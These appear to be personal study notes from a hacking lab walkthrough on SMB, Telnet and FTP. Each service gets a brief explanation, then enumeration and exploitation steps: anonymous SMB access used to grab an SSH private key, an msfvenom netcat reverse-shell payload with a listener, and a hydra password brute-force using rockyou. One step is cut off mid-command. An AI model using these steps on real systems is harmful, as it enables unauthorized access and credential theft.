# SMB:

  ## What is SMB:
   1.  SMB - Server Message Block Protocol - is a client-server communication protocol used for sharing access to files, printers, serial ports and other resources on a network
   2.  The SMB protocol is known as a response-request protocol, meaning that it transmits multiple messages between the client and server to establish a connection. Clients connect to servers using TCP/IP (actually NetBIOS over TCP/IP as specified in RFC1001 and RFC1002), NetBEUI or IPX/SPX.
   3.  Microsoft Windows operating systems since Windows 95 have included client and server SMB protocol support. Samba, an open source server that supports the SMB protocol, was released for Unix systems.

  ## Enumerating and Exploiting SMB:
    1. SMB can often be a great starting point for an attacker looking to discover sensitive information — you'd be surprised what is sometimes included on these shares.
    2. Look for open ports 139/445 for SMB
    3 Run enum4linux ip to get basic details about smb like share names, workgroup and OS versions.
    4. smbclient //10.10.244.174/profiles -U Anonymous -p 139   (used to connect to server using smbclient)
(administrator, guest, krbtgt, domain admins, root)
    5. You can see any users and take note of it about the shares also like ssh
    6. Go to .ssh and see id_rsa
    7. Download and chmod 600 id_rsa
    8. ssh -i id_rsa cactus@ip_machine
  
# TELNET:

   ## What is Telnet:
    1. telnet client, to connect to and execute commands on a remote machine that's hosting a telnet server.
    2. The telnet client will establish a connection with the server. The client will then become a virtual terminal- allowing you to interact with the remote host.
    3. telnet 10.10.10.3 23 
    4. telnet is replaced by ssh

   ## Enumeration and Exploitation:
    1. nmap -A -p- ip_machine
    2. Open port 8012 lets connect to telnet
    3. telnet <ip> 8012
    4. Start a tcpdump listener on your local machine.
         sudo tcpdump ip proto \\icmp -i eth0
    5. In that telnet session try giving ping localip -c 1 and you can see the information in tcpdump
    6. lets create reverse shell using msfvenom
       "msfvenom -p cmd/unix/reverse_netcat lhost=[local tun0 ip] lport=4444 R"

     -p = payload
     lhost = our local host IP address (this is your machine's IP address)
     lport = the port to listen on (this is the port on your machine)
     R = export the payload in raw format
   7. Copy this payload into telnet session and open nc -lvp 4444 in local machine and run below command in telnet session.
          .RUN mkfifo

# FTP:
   ## Understadning FTP:
   1. a protocol used to allow remote transfer of files over a network. It uses a client-server model to do this, and- as we'll come on to later- relays commands and data in a very efficient way.
   2. As their names imply, the command channel is used for transmitting commands as well as replies to those commands, while the data channel is used for transferring data.
  ## Enumerating and exploiting:
   1. ftp <ip>
   2. login as anonymous and leave password and check ls
   3. Donwload the contents using get and see any possible usernames.
   4. bruteforce for password using got usernames using hydra
"hydra -t 4 -l dale -P /usr/share/wordlists/rockyou.txt -vV 10.10.10.6 ftp"
   5. try connecting to ftp using username and password.

   